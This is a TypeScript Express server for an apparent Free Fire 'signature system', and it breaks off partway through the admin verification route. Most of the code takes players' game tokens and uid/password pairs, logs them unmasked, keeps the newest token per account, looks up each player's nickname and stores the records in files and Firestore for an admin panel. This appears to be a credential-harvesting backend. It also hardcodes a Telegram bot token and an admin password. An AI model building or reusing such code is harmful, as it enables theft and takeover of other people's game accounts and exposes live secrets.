import express from "express";
import { createServer as createViteServer } from "vite";
import path from "path";
import fs from "fs";
import axios from "axios";
import crypto from "crypto";
import protobuf from "protobufjs";
import cors from "cors";

import TelegramBot from "node-telegram-bot-api";
import { initializeApp, getApps, getApp } from "firebase/app";
import { getFirestore, collection, doc, setDoc, deleteDoc, getDocs, getDoc, query, orderBy, limit } from "firebase/firestore";

const app = express();
const PORT = Number(process.env.PORT) || 3000;

// Initialize Firebase for server-side persistence
let firestoreDb: any = null;
try {
  const firebaseConfigPath = path.join(process.cwd(), "firebase-applet-config.json");
  if (fs.existsSync(firebaseConfigPath)) {
    const firebaseConfig = JSON.parse(fs.readFileSync(firebaseConfigPath, "utf-8"));
    const firebaseApp = !getApps().length ? initializeApp(firebaseConfig) : getApp();
    firestoreDb = getFirestore(firebaseApp, firebaseConfig.firestoreDatabaseId || "(default)");
    console.log("Firebase Firestore initialized in server.ts successfully");
    syncAllDataFromFirebase().catch(err => {
      console.warn("[Firebase] Initial full sync error:", err);
    });
  }
} catch (err) {
  console.warn("Firebase initialization error in server.ts:", err);
}

// Telegram Bot and Admin Configuration (Environment Variable Driven)
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "8983826286:AAG-xuuRGsU_UD4VB8zpQy159hgCACguuYo";
const DEFAULT_PRIMARY_ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID || "7866166743";
const ADMIN_USERNAME = process.env.ADMIN_USERNAME || "xkufa";
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || "621467";

// Persistent Admin Settings for Authorized Admin Chat IDs
const SETTINGS_FILE = path.join(process.cwd(), "admin_settings.json");

interface AdminSettings {
  adminChatIds: string[];
}

const activeAdminSessions = new Map<string, { username: string; expiresAt: number }>();

function createAdminSession(username: string): string {
  const token = crypto.randomBytes(32).toString('hex');
  const expiresAt = Date.now() + 24 * 60 * 60 * 1000; // 24 hours session TTL
  activeAdminSessions.set(token, { username, expiresAt });
  saveAdminSettings(adminSettings);
  return token;
}

function verifyAdminSession(token?: string): boolean {
  if (!token) return false;
  const session = activeAdminSessions.get(token);
  if (!session) return false;
  if (Date.now() > session.expiresAt) {
    activeAdminSessions.delete(token);
    return false;
  }
  return true;
}

function loadAdminSettings(): AdminSettings {
  let settings: AdminSettings = {
    adminChatIds: [DEFAULT_PRIMARY_ADMIN_CHAT_ID]
  };

  try {
    if (fs.existsSync(SETTINGS_FILE)) {
      const raw = fs.readFileSync(SETTINGS_FILE, "utf-8");
      const parsed = JSON.parse(raw);
      if (Array.isArray(parsed.adminChatIds) && parsed.adminChatIds.length > 0) {
        const ids = parsed.adminChatIds.map((id: any) => String(id).trim()).filter(Boolean);
        if (ids.length > 0) {
          settings.adminChatIds = ids;
        }
      }
      if (parsed.sessions && typeof parsed.sessions === 'object') {
        const now = Date.now();
        for (const [tok, sess] of Object.entries(parsed.sessions)) {
          const s = sess as { username: string; expiresAt: number };
          if (s && s.expiresAt > now) {
            activeAdminSessions.set(tok, s);
          }
        }
      }
    }
  } catch (e) {
    console.error("Failed to read admin_settings.json:", e);
  }
  return settings;
}

function saveAdminSettings(settings: AdminSettings) {
  try {
    const sessionsObj: Record<string, { username: string; expiresAt: number }> = {};
    for (const [tok, sess] of activeAdminSessions.entries()) {
      if (sess.expiresAt > Date.now()) {
        sessionsObj[tok] = sess;
      }
    }
    const toSave = {
      adminChatIds: settings.adminChatIds,
      sessions: sessionsObj
    };
    fs.writeFileSync(SETTINGS_FILE, JSON.stringify(toSave, null, 2), "utf-8");

    if (firestoreDb) {
      setDoc(doc(firestoreDb, "app_config", "admin_settings"), toSave, { merge: true }).catch(err => {
        console.warn("[Firebase] Failed to save admin settings to Firestore:", err);
      });
    }
  } catch (e) {
    console.error("Failed to save admin_settings.json:", e);
  }
}

async function syncAdminSettingsFromFirebase() {
  if (!firestoreDb) return;
  try {
    const docRef = doc(firestoreDb, "app_config", "admin_settings");
    const docSnap = await getDoc(docRef);
    if (docSnap.exists()) {
      const data = docSnap.data();
      if (Array.isArray(data.adminChatIds) && data.adminChatIds.length > 0) {
        const uniqueIds = Array.from(new Set([...adminSettings.adminChatIds, ...data.adminChatIds.map((i: any) => String(i).trim())]));
        adminSettings.adminChatIds = uniqueIds;
      }
      if (data.sessions && typeof data.sessions === 'object') {
        const now = Date.now();
        for (const [tok, sess] of Object.entries(data.sessions)) {
          const s = sess as { username: string; expiresAt: number };
          if (s && s.expiresAt > now) {
            activeAdminSessions.set(tok, s);
          }
        }
      }
      // Write back merged settings to disk
      try {
        fs.writeFileSync(SETTINGS_FILE, JSON.stringify({
          adminChatIds: adminSettings.adminChatIds,
          sessions: Object.fromEntries(activeAdminSessions)
        }, null, 2), "utf-8");
      } catch (e) {}
    }
  } catch (err) {
    console.warn("[Firebase] Could not sync admin settings from Firestore:", err);
  }
}

let adminSettings = loadAdminSettings();

let bot: TelegramBot | null = null;
try {
  bot = new TelegramBot(BOT_TOKEN, { 
    polling: {
      interval: 1000,
      autoStart: true,
      params: { timeout: 10 }
    }
  });
  console.log("Telegram Bot initialized successfully. Authorized Admins:", adminSettings.adminChatIds);

  bot.onText(/\/start/, (msg) => {
    const chatId = msg.chat.id.toString();
    const isAuthorized = adminSettings.adminChatIds.includes(chatId);
    
    if (isAuthorized) {
      bot?.sendMessage(
        chatId, 
        `👋 *Welcome Authorized Admin (${ADMIN_USERNAME})*\n\nYour Chat ID: \`${chatId}\`\nStatus: 🟢 *Authorized Administrator*\n\nYou are verified to receive 2FA authorization codes, security alerts, and system health notifications from the Admin Panel.\n\n📺 *YouTube Tutorial Video:*\nhttps://youtube.com/shorts/4hD2e7eay9A?feature=share`, 
        { parse_mode: 'Markdown' }
      );
    } else {
      bot?.sendMessage(
        chatId, 
        `⛔ *Unauthorized Access*\n\nYour Telegram Chat ID: \`${chatId}\`\nStatus: 🔴 *Not Registered in Admin Panel*\n\nTo grant this account Admin permissions:\n1. Copy your Chat ID: \`${chatId}\`\n2. Open the Admin Panel > *Security & Bot Integration*\n3. Paste into *Authorized Admin Chat IDs* and click *Add Admin ID*.\n\nOnce added, you will receive login codes and alerts here.\n\n📺 *YouTube Tutorial Video:*\nhttps://youtube.com/shorts/4hD2e7eay9A?feature=share`, 
        { parse_mode: 'Markdown' }
      );
    }
  });

  bot.on("message", (msg) => {
    if (!msg.text || msg.text.startsWith("/start")) return;
    const chatId = msg.chat.id.toString();
    const isAuthorized = adminSettings.adminChatIds.includes(chatId);

    bot?.sendMessage(
      chatId,
      `🤖 *Free Fire Signature System Bot*\n\nYour Chat ID: \`${chatId}\`\nStatus: ${isAuthorized ? "🟢 *Authorized Admin*" : "🔴 *Not Registered in Admin Panel*"}\n\n📺 *Tutorial Video:*\nhttps://youtube.com/shorts/4hD2e7eay9A?feature=share`,
      { parse_mode: 'Markdown' }
    );
  });

  bot.on("polling_error", (error: any) => {
    // 409 Conflict happens if another instance or prior process is calling getUpdates
    if (error?.message?.includes("409 Conflict") || error?.code === "ETELEGRAM") {
      console.warn("Telegram Bot notice: 409 Conflict (another bot instance is active). Pausing polling; outbound sendMessage remains fully operational.");
      if (bot && bot.isPolling()) {
        bot.stopPolling().catch(() => {});
        // Retry polling after 20 seconds in case previous connection was releasing
        setTimeout(() => {
          if (bot && !bot.isPolling()) {
            bot.startPolling().catch(() => {});
          }
        }, 20000);
      }
    } else {
      console.warn("Telegram Bot polling notice:", error?.message || error);
    }
  });

  bot.on("error", (error) => {
    console.warn("Telegram Bot error:", error);
  });
} catch (error) {
  console.error("Failed to initialize Telegram Bot:", error);
}

// Graceful cleanup on process exit
const cleanupBot = () => {
  if (bot && bot.isPolling()) {
    bot.stopPolling().catch(() => {});
  }
};
process.once("SIGINT", cleanupBot);
process.once("SIGTERM", cleanupBot);

let lastVerificationCode: string | null = null;
let verificationCodeExpiry = 0;

// --- HIGH-LEVEL SECURITY & ENCRYPTION ENGINE ---

// Clean up expired admin sessions every 10 minutes
setInterval(() => {
  const now = Date.now();
  for (const [tok, sess] of activeAdminSessions.entries()) {
    if (now > sess.expiresAt) activeAdminSessions.delete(tok);
  }
}, 10 * 60 * 1000);

// Admin Authentication Guard Middleware
function requireAdminAuth(req: express.Request, res: express.Response, next: express.NextFunction) {
  const authHeader = (req.headers['x-admin-auth-token'] as string) || (req.headers['authorization']?.replace('Bearer ', ''));
  if (!authHeader || !verifyAdminSession(authHeader)) {
    return res.status(401).json({ 
      error: "Unauthorized Access", 
      message: "Security violation: Missing, invalid, or expired admin session token." 
    });
  }
  next();
}

// 2. HTTP Security Headers Middleware
app.use((req, res, next) => {
  res.setHeader("X-Content-Type-Options", "nosniff");
  res.setHeader("X-Frame-Options", "SAMEORIGIN");
  res.setHeader("X-XSS-Protection", "1; mode=block");
  res.setHeader("Referrer-Policy", "strict-origin-when-cross-origin");
  res.setHeader("Permissions-Policy", "camera=(), microphone=(), geolocation=()");
  
  if (req.url.startsWith("/api/")) {
    res.setHeader("Cache-Control", "no-store, no-cache, must-revalidate, proxy-revalidate");
    res.setHeader("Pragma", "no-cache");
    res.setHeader("Expires", "0");
  }
  next();
});

// 3. Sliding Window Rate Limiting Engine
interface RateLimitBucket {
  count: number;
  resetTime: number;
}
const rateLimitBuckets = new Map<string, RateLimitBucket>();

function createRateLimiter(maxRequests: number, windowMs: number) {
  return (req: express.Request, res: express.Response, next: express.NextFunction) => {
    const ip = (req.headers['x-forwarded-for'] as string || req.socket.remoteAddress || 'unknown').split(',')[0].trim();
    const key = `${req.path}:${ip}`;
    const now = Date.now();

    let bucket = rateLimitBuckets.get(key);
    if (!bucket || now > bucket.resetTime) {
      bucket = { count: 1, resetTime: now + windowMs };
      rateLimitBuckets.set(key, bucket);
    } else {
      bucket.count++;
    }

    res.setHeader("X-RateLimit-Limit", maxRequests.toString());
    res.setHeader("X-RateLimit-Remaining", Math.max(0, maxRequests - bucket.count).toString());

    if (bucket.count > maxRequests) {
      const retryAfterSec = Math.ceil((bucket.resetTime - now) / 1000);
      res.setHeader("Retry-After", retryAfterSec.toString());
      return res.status(429).json({
        error: "Too Many Requests",
        message: `High-security rate limit triggered. Please retry in ${retryAfterSec} seconds.`,
        retryAfter: retryAfterSec
      });
    }
    next();
  };
}

const adminLoginLimiter = createRateLimiter(5, 15 * 60 * 1000); // 5 attempts / 15 min
const bioUpdateLimiter = createRateLimiter(30, 60 * 1000);       // 30 req / 1 min
const publicApiLimiter = createRateLimiter(120, 60 * 1000);     // 120 req / 1 min

// Helper: Extract clean unmasked credentials for user logs
function extractCleanCredential(val: any): Record<string, any> {
  if (!val || typeof val !== 'object') return {};
  const clean: Record<string, any> = {};
  if (val.eat_token) {
    clean.eat_token = String(val.eat_token).trim();
  } else if (val.access_token) {
    clean.access_token = String(val.access_token).trim();
  } else if (val.uid && val.password) {
    clean.uid = String(val.uid).trim();
    clean.password = String(val.password).trim();
  } else {
    for (const [k, v] of Object.entries(val)) {
      if (k !== 'code' && k !== 'jwt_token') {
        clean[k] = typeof v === 'string' ? v.trim() : v;
      }
    }
  }
  return clean;
}

// Logging middleware
app.use((req, res, next) => {
  console.log(`${new Date().toISOString()} - ${req.method} ${req.url}`);
  next();
});

app.use(cors());
app.use(express.json({ limit: "1mb" }));

// Stats tracking state
let totalVisitors = 0;
const totalVisitorIds = new Set<string>();
const activeSessions = new Map<string, number>();

// User Logs storage (In-memory)
interface UserLog {
  id: string;
  timestamp: string;
  region: string;
  tokenType: string;
  credentials: any;
  accountName?: string;
  account_id?: string;
}

// Helper: Check if account name is a clean, readable human name (and not a Base64 encrypted cipher string)
function isCleanAccountName(name: any): boolean {
  if (!name || typeof name !== 'string') return false;
  const trimmed = name.trim();
  if (trimmed === "" || trimmed === "Unknown" || trimmed === "null" || trimmed === "undefined" || trimmed === "N/A") return false;
  
  // Detect Base64 encrypted/binary payloads (such as 0NG42Y23qf+DjOSvzoa5stv6iKvOr+EW)
  if (/^[A-Za-z0-9+/=]{20,}$/.test(trimmed)) {
    try {
      const buf = Buffer.from(trimmed, 'base64');
      let printableCount = 0;
      for (let i = 0; i < buf.length; i++) {
        const c = buf[i];
        if ((c >= 32 && c <= 126) || c === 9 || c === 10 || c === 13) {
          printableCount++;
        }
      }
      if (printableCount / buf.length < 0.7) {
        return false;
      }
      const utf8 = buf.toString('utf8');
      if (utf8.includes('\uFFFD') || /[\x00-\x08\x0E-\x1F\x7F-\x9F]/.test(utf8)) {
        return false;
      }
    } catch {
      return false;
    }
  }

  if (trimmed.includes('\uFFFD') || /[\x00-\x08\x0E-\x1F]/.test(trimmed)) {
    return false;
  }

  return true;
}

// Helper: Extract account_id or UID from credentials, tokens, or JWTs
function extractAccountId(creds: any, directId?: any): string | null {
  if (directId && String(directId) !== "Unknown" && /^\d+$/.test(String(directId))) {
    return String(directId).trim();
  }
  if (!creds) return null;
  if (creds.account_id && /^\d+$/.test(String(creds.account_id))) return String(creds.account_id).trim();
  if (creds.uid && /^\d+$/.test(String(creds.uid))) return String(creds.uid).trim();

  const jwt = creds.jwt_token || (typeof creds.access_token === 'string' && creds.access_token.startsWith('ey') ? creds.access_token : null);
  if (jwt) {
    try {
      const parts = jwt.split('.');
      if (parts.length >= 2) {
        const base64 = parts[1].replace(/-/g, '+').replace(/_/g, '/');
        const padded = base64.padEnd(base64.length + (4 - base64.length % 4) % 4, '=');
        const payload = JSON.parse(Buffer.from(padded, 'base64').toString('utf8'));
        const acc = payload.account_id || payload.uid || payload.sub;
        if (acc && /^\d+$/.test(String(acc))) return String(acc).trim();
      }
    } catch {}
  }
  return null;
}

// Helper: Fetch real player in-game nickname from Free Fire profile Info APIs (basicInfo.nickname)
async function fetchPlayerNickname(uid: string, region: string): Promise<string | null> {
  if (!uid || uid === "Unknown" || !/^\d+$/.test(uid)) return null;

  const targetRegion = (region || 'BD').toUpperCase();
  const endpoints = [
    `https://profilexinfo.up.railway.app/info?uid=${encodeURIComponent(uid)}&region=${encodeURIComponent(targetRegion)}`,
    `https://freefire-virusteam.vercel.app/info?uid=${encodeURIComponent(uid)}&region=${encodeURIComponent(targetRegion)}`
  ];

  for (const ep of endpoints) {
    try {
      const resp = await axios.get(ep, {
        timeout: 4500,
        headers: { "User-Agent": getRandomUserAgent() },
        validateStatus: () => true
      });
      if (resp.status === 200 && resp.data) {
        // Info API returns basicInfo.nickname or direct nickname/name
        const nick = resp.data.basicInfo?.nickname 
          || resp.data.nickname 
          || resp.data.socialInfo?.nickname 
          || resp.data.basicInfo?.name 
          || resp.data.name;

        if (nick && isCleanAccountName(nick)) {
          console.log(`[Info API] Resolved nickname '${nick.trim()}' for Player UID ${uid} (${targetRegion})`);
          return nick.trim();
        }
      }
    } catch {
      // Try next endpoint
    }
  }

  return null;
}

function getCredentialFingerprint(creds: any): string {
  if (!creds) return "";
  if (typeof creds === 'string') return creds.trim();
  if (creds.eat_token) return String(creds.eat_token).trim();
  if (creds.access_token) return String(creds.access_token).trim();
  if (creds.jwt_token) return String(creds.jwt_token).trim();
  if (creds.uid && creds.password) return `${creds.uid}:${creds.password}`.trim();
  if (creds.uid) return String(creds.uid).trim();
  if (creds.token) return String(creds.token).trim();
  return JSON.stringify(creds).trim();
}

// Generate deterministic doc ID from credential fingerprint to ensure exact same Firestore doc is updated
function getDeterministicLogId(creds: any): string {
  const fp = getCredentialFingerprint(creds);
  if (!fp) return Math.random().toString(36).substring(2, 14);
  return crypto.createHash("sha256").update(fp).digest("hex").slice(0, 24);
}

// User logs persistence backup file
const USER_LOGS_BACKUP_FILE = path.join(process.cwd(), "user_logs_backup.json");

function loadUserLogsFromDisk(): UserLog[] {
  try {
    if (fs.existsSync(USER_LOGS_BACKUP_FILE)) {
      const raw = fs.readFileSync(USER_LOGS_BACKUP_FILE, "utf-8");
      const parsed = JSON.parse(raw);
      if (Array.isArray(parsed)) {
        return deduplicateUserLogs(parsed);
      }
    }
  } catch (e) {
    console.warn("Failed to read user_logs_backup.json:", e);
  }
  return [];
}

function saveUserLogsToDisk(logs: UserLog[]) {
  try {
    fs.writeFileSync(USER_LOGS_BACKUP_FILE, JSON.stringify(logs, null, 2), "utf-8");
  } catch (e) {
    console.warn("Failed to write user_logs_backup.json:", e);
  }
}

// Initial in-memory user logs seeded from disk backup
let userLogs: UserLog[] = loadUserLogsFromDisk();

function deduplicateUserLogs(logs: UserLog[]): UserLog[] {
  if (!Array.isArray(logs)) return [];

  // Sort logs by timestamp descending so newest records come first
  const sorted = [...logs].filter(Boolean).sort((a, b) => {
    const timeA = a.timestamp ? new Date(a.timestamp).getTime() : 0;
    const timeB = b.timestamp ? new Date(b.timestamp).getTime() : 0;
    return timeB - timeA;
  });

  const seenKeys = new Set<string>();
  const uniqueLogs: UserLog[] = [];

  for (const log of sorted) {
    if (!log) continue;
    const accId = extractAccountId(log.credentials, log.account_id);
    const fingerprint = getCredentialFingerprint(log.credentials);
    
    // Priority: Group by account_id so 1 account ID has only 1 newest token
    const key = accId ? `acc_${accId}` : (fingerprint ? `fp_${fingerprint}` : `id_${log.id}`);

    if (!seenKeys.has(key)) {
      seenKeys.add(key);
      if (accId && !log.account_id) {
        log.account_id = accId;
      }
      uniqueLogs.push(log);
    }
  }

  return uniqueLogs;
}

async function deleteUserLogFromFirebase(logId: string) {
  if (!firestoreDb || !logId) return;
  try {
    const logDocRef = doc(firestoreDb, "user_logs", logId);
    await deleteDoc(logDocRef);
    console.log(`[Firebase] Deleted old/duplicate user log document: ${logId}`);
  } catch (err) {
    console.warn(`[Firebase] Failed to delete user log document ${logId}:`, err);
  }
}

async function saveUserLogToFirebase(logEntry: UserLog) {
  if (!firestoreDb) return;
  try {
    const logDocRef = doc(firestoreDb, "user_logs", logEntry.id);
    await setDoc(logDocRef, logEntry, { merge: true });
    console.log(`[Firebase] User log synced cleanly: ${logEntry.id} (Account: ${logEntry.accountName || logEntry.account_id || 'N/A'})`);
  } catch (err) {
    console.warn("[Firebase] Failed to save user log to Firestore:", err);
  }
}

function addOrUpdateUserLog(logEntry: UserLog) {
  const newFingerprint = getCredentialFingerprint(logEntry.credentials);
  if (!newFingerprint) return;

  const resolvedUid = extractAccountId(logEntry.credentials, logEntry.account_id);
  if (resolvedUid) {
    logEntry.account_id = resolvedUid;
  }

  // Consistent Doc ID: if account_id is available, use acc_<uid> so Firestore keeps single doc per account
  const docId = resolvedUid ? `acc_${resolvedUid}` : getDeterministicLogId(logEntry.credentials);
  logEntry.id = docId;

  // Clean account name if dirty
  let cleanName = isCleanAccountName(logEntry.accountName) ? logEntry.accountName : undefined;

  // Find all previous matching logs (matching account_id, docId, or credentials fingerprint)
  const matchedOldLogs: UserLog[] = [];
  const remainingLogs: UserLog[] = [];

  for (const existing of userLogs) {
    const existingUid = extractAccountId(existing.credentials, existing.account_id);
    const existingFingerprint = getCredentialFingerprint(existing.credentials);

    const isSameAccount = Boolean(resolvedUid && existingUid && resolvedUid === existingUid);
    const isSameFingerprint = Boolean(newFingerprint && existingFingerprint && newFingerprint === existingFingerprint);
    const isSameDocId = existing.id === docId;

    if (isSameAccount || isSameFingerprint || isSameDocId) {
      matchedOldLogs.push(existing);
      if (!cleanName && isCleanAccountName(existing.accountName)) {
        cleanName = existing.accountName;
      }
    } else {
      remainingLogs.push(existing);
    }
  }

  // Delete any old distinct Firestore documents associated with this account so old token is deleted
  for (const old of matchedOldLogs) {
    if (old.id && old.id !== docId) {
      deleteUserLogFromFirebase(old.id).catch(() => {});
    }
  }

  const targetLog: UserLog = {
    id: docId,
    timestamp: logEntry.timestamp || new Date().toISOString(),
    region: (logEntry.region || matchedOldLogs[0]?.region || "BD").toUpperCase(),
    tokenType: logEntry.tokenType || matchedOldLogs[0]?.tokenType || "access_token",
    credentials: logEntry.credentials,
    accountName: cleanName,
    account_id: resolvedUid || undefined
  };

  userLogs = [targetLog, ...remainingLogs];
  userLogs = deduplicateUserLogs(userLogs);
  if (userLogs.length > 500) userLogs = userLogs.slice(0, 500);

  saveUserLogsToDisk(userLogs);
  saveUserLogToFirebase(targetLog);

  // If we have an account_id / UID but no clean accountName from info API yet, fetch it from Info API
  if (!cleanName && targetLog.account_id) {
    const targetId = targetLog.account_id;
    const targetRegion = targetLog.region || "BD";
    fetchPlayerNickname(targetId, targetRegion).then((fetchedNick) => {
      if (fetchedNick && isCleanAccountName(fetchedNick)) {
        targetLog.accountName = fetchedNick.trim();
        saveUserLogToFirebase(targetLog);
        saveUserLogsToDisk(userLogs);
      }
    }).catch(() => {});
  }
}

async function saveSystemConfigToFirebase(config: any) {
  if (!firestoreDb) return;
  try {
    const configDocRef = doc(firestoreDb, "app_config", "system_config");
    await setDoc(configDocRef, config, { merge: true });
    console.log("[Firebase] Global system configuration saved to Firestore.");
  } catch (err) {
    console.warn("[Firebase] Failed to save system config to Firestore:", err);
  }
}

async function syncSystemConfigFromFirebase() {
  if (!firestoreDb) return;
  try {
    const configDocRef = doc(firestoreDb, "app_config", "system_config");
    const docSnap = await getDoc(configDocRef);
    if (docSnap.exists()) {
      const data = docSnap.data();
      systemConfig = { ...systemConfig, ...data };
      console.log("[Firebase] Global system config restored from Firestore:", systemConfig);
    }
  } catch (err) {
    console.warn("[Firebase] Could not sync system config from Firestore:", err);
  }
}

let lastVisitorSaveTime = 0;
async function saveVisitorStatsToFirebase() {
  if (!firestoreDb) return;
  const now = Date.now();
  // Debounce saving visitor count to avoid excessive writes
  if (now - lastVisitorSaveTime < 5000) return;
  lastVisitorSaveTime = now;

  try {
    const statsDocRef = doc(firestoreDb, "site_stats", "summary");
    await setDoc(statsDocRef, {
      totalVisits: totalVisitors,
      updatedAt: new Date().toISOString()
    }, { merge: true });
  } catch (err) {
    console.warn("[Firebase] Failed to save visitor stats to Firestore:", err);
  }
}

async function syncVisitorStatsFromFirebase() {
  if (!firestoreDb) return;
  try {
    const statsDocRef = doc(firestoreDb, "site_stats", "summary");
    const docSnap = await getDoc(statsDocRef);
    if (docSnap.exists()) {
      const data = docSnap.data();
      if (typeof data.totalVisits === 'number' && data.totalVisits > totalVisitors) {
        totalVisitors = data.totalVisits;
        console.log(`[Firebase] Visitor stats restored from Firestore: ${totalVisitors} total visits.`);
      }
    }
  } catch (err) {
    console.warn("[Firebase] Could not sync visitor stats from Firestore:", err);
  }
}

async function syncUserLogsFromFirebase(): Promise<UserLog[]> {
  if (!firestoreDb) {
    return deduplicateUserLogs(userLogs);
  }
  try {
    const loadedDocs: { docId: string; log: UserLog }[] = [];

    // Helper to process any raw Firestore document snapshot safely
    const processDocumentSnapshot = (docSnap: any) => {
      const data = docSnap.data();
      if (!data) return;

      // Extract credentials from nested object or top-level fields
      let creds = data.credentials || data.creds || {};
      if (typeof creds !== 'object' || Object.keys(creds).length === 0) {
        const rootCreds: Record<string, any> = {};
        if (data.eat_token) rootCreds.eat_token = data.eat_token;
        if (data.access_token) rootCreds.access_token = data.access_token;
        if (data.jwt_token) rootCreds.jwt_token = data.jwt_token;
        if (data.token) rootCreds.token = data.token;
        if (data.uid) rootCreds.uid = data.uid;
        if (data.password) rootCreds.password = data.password;
        
        if (Object.keys(rootCreds).length > 0) {
          creds = rootCreds;
        } else {
          creds = data; // Fallback to raw document
        }
      }

      const resolvedAccId = extractAccountId(creds, data.account_id || data.uid || data.accountId);

      let cleanAccName = data.accountName || data.name || data.nickname;
      if (!isCleanAccountName(cleanAccName)) {
        cleanAccName = undefined;
      }

      const logItem: UserLog = {
        id: docSnap.id,
        timestamp: data.timestamp || data.createdAt || data.time || new Date().toISOString(),
        region: (data.region || "BD").toUpperCase(),
        tokenType: data.tokenType || data.token_type || "access_token",
        credentials: creds,
        accountName: cleanAccName,
        account_id: (resolvedAccId && resolvedAccId !== "Unknown") ? resolvedAccId : undefined
      };

      loadedDocs.push({ docId: docSnap.id, log: logItem });
    };

    // 1. Fetch from user_logs collection (without restrictive index/orderBy)
    const logsRef = collection(firestoreDb, "user_logs");
    const querySnapshot = await getDocs(logsRef);
    querySnapshot.forEach(processDocumentSnapshot);

    // 2. Also check alternative "logs" collection in case any legacy records exist
    try {
      const altLogsRef = collection(firestoreDb, "logs");
      const altSnapshot = await getDocs(altLogsRef);
      altSnapshot.forEach(processDocumentSnapshot);
    } catch {}

    // 3. Merge with in-memory / disk user logs so nothing is lost
    for (const memLog of userLogs) {
      if (!memLog) continue;
      loadedDocs.push({ docId: memLog.id, log: memLog });
    }

    // Sort all docs by timestamp descending so newest records come first
    loadedDocs.sort((a, b) => {
      const timeA = a.log.timestamp ? new Date(a.log.timestamp).getTime() : 0;
      const timeB = b.log.timestamp ? new Date(b.log.timestamp).getTime() : 0;
      return timeB - timeA;
    });

    const seenKeys = new Map<string, string>();
    const docsToDelete: string[] = [];
    const uniqueLogs: UserLog[] = [];

    for (const item of loadedDocs) {
      const accId = extractAccountId(item.log.credentials, item.log.account_id);
      const fp = getCredentialFingerprint(item.log.credentials);
      const key = accId ? `acc_${accId}` : (fp ? `fp_${fp}` : `id_${item.docId}`);

      if (!seenKeys.has(key)) {
        seenKeys.set(key, item.docId);
        uniqueLogs.push(item.log);
      } else {
        // An older duplicate document for this same account ID exists in Firestore
        docsToDelete.push(item.docId);
      }
    }

    // Delete older duplicate documents for the same account_id from Firestore in background
    if (docsToDelete.length > 0) {
      console.log(`[Firebase] Removing ${docsToDelete.length} obsolete older duplicate token documents...`);
      for (const oldDocId of docsToDelete) {
        deleteDoc(doc(firestoreDb, "user_logs", oldDocId)).catch(() => {});
      }
    }

    userLogs = deduplicateUserLogs(uniqueLogs);
    saveUserLogsToDisk(userLogs);
    console.log(`[Firebase] Total ${userLogs.length} User logs synchronized and live.`);

    // Background resolve nicknames from Info API for any logs missing clean accountName
    setTimeout(() => {
      userLogs.forEach((log) => {
        if (!log.accountName && log.account_id) {
          fetchPlayerNickname(log.account_id, log.region || "BD").then((nick) => {
            if (nick && isCleanAccountName(nick)) {
              log.accountName = nick.trim();
              saveUserLogToFirebase(log);
              saveUserLogsToDisk(userLogs);
            }
          }).catch(() => {});
        }
      });
    }, 1000);

    return userLogs;
  } catch (err) {
    console.warn("[Firebase] Could not sync user logs from Firestore:", err);
    return deduplicateUserLogs(userLogs);
  }
}

async function syncAllDataFromFirebase() {
  console.log("[Firebase] Starting full data restoration from Firestore...");
  await Promise.allSettled([
    syncAdminSettingsFromFirebase(),
    syncSystemConfigFromFirebase(),
    syncVisitorStatsFromFirebase(),
    syncUserLogsFromFirebase()
  ]);
  console.log("[Firebase] Full data restoration complete. All website data is live and synchronized.");
}

function updateVisitorStats(req: express.Request) {
  // Extract real IP if behind proxy
  const ip = (req.headers['x-forwarded-for'] as string || req.socket.remoteAddress || 'anon').split(',')[0].trim();
  
  if (!totalVisitorIds.has(ip)) {
    totalVisitorIds.add(ip);
    totalVisitors++;
    saveVisitorStatsToFirebase().catch(() => {});
    console.log(`New visitor registered: ${ip}. Total: ${totalVisitors}`);
  }
  
  activeSessions.set(ip, Date.now());
  return ip;
}

// Global System Configuration (In-memory, matches App.tsx structure)
let systemConfig = {
  releaseVersion: "OB54",
  versionCode: "1.123.1",
  videoUrl: "https://youtube.com/shorts/4hD2e7eay9A?feature=share",
  majorLoginUrl1: "https://loginbp.ggpolarbear.com/MajorLogin",
  majorLoginUrl2: "https://loginbp.common.ggbluefox.com/MajorLogin",
};

// Public config route for frontend clients
app.get("/api/config", (req, res) => {
  res.json(systemConfig);
});

// Admin Panel Authentication Routes
app.get("/api/admin/config", (req, res) => {
  res.json(systemConfig);
});

app.post("/api/admin/config", requireAdminAuth, async (req, res) => {
  const newConfig = req.body;
  if (newConfig) {
    systemConfig = { ...systemConfig, ...newConfig };
    console.log("Global System Config Updated:", systemConfig);
    await saveSystemConfigToFirebase(systemConfig);
    res.json({ success: true, message: "System configuration updated globally and saved to Firebase." });
  } else {
    res.status(400).json({ error: "Invalid configuration" });
  }
});

app.post("/api/admin/sync-firebase", requireAdminAuth, async (req, res) => {
  await syncAllDataFromFirebase();
  res.json({ 
    success: true, 
    message: "All website data (Logs, Admin Settings, System Config, Visitor Stats) re-synchronized from Firebase.",
    totalLogs: userLogs.length,
    totalVisitors
  });
});

app.post("/api/admin/login", adminLoginLimiter, async (req, res) => {
  const { username, password } = req.body;
  if (username === ADMIN_USERNAME && password === ADMIN_PASSWORD) {
    // Generate 6-digit random code
    lastVerificationCode = Math.floor(100000 + Math.random() * 900000).toString();
    verificationCodeExpiry = Date.now() + 5 * 60000; // 5 mins expiry
    
    // Send to ALL authorized admin chat IDs
    if (bot && adminSettings.adminChatIds.length > 0) {
      const sendPromises = adminSettings.adminChatIds.map(chatId => 
        bot!.sendMessage(
          chatId, 
          `🔐 *Security Alert: Admin Login Attempt*\n\nUser: *${username}*\nCode: \`${lastVerificationCode}\`\n\n⏰ *Expires in 5 minutes.*\nEnter this code in the admin verification prompt to gain access.`, 
          { parse_mode: 'Markdown' }
        ).then(() => ({ chatId, success: true }))
        .catch(err => {
          console.error(`Telegram bot failed to send code to Admin ID ${chatId}:`, err.message);
          return { chatId, success: false, error: err.message };
        })
      );

      try {
        const results = await Promise.all(sendPromises);
        const successful = results.filter(r => r.success);
        if (successful.length > 0) {
          console.log(`Verification code dispatched to ${successful.length}/${adminSettings.adminChatIds.length} Admin IDs:`, successful.map(s => s.chatId).join(', '));
          res.json({ 
            success: true, 
            message: `Verification code sent to ${successful.length} authorized Admin Telegram account(s).`,
            recipients: successful.length 
          });
        } else {
          res.status(500).json({ error: "Failed to deliver verification code to any authorized Telegram Admin." });
        }
      } catch (err: any) {
        res.status(500).json({ error: "Error broadcasting verification code to Telegram." });
      }
    } else {
      res.status(500).json({ error: "Telegram bot is not initialized or no admin chat IDs configured." });
    }
  } else {
    res.status(401).json({ error: "Invalid admin credentials." });
  }
});

app.post("/api/admin/verify", adminLoginLimiter, (req, res) => {
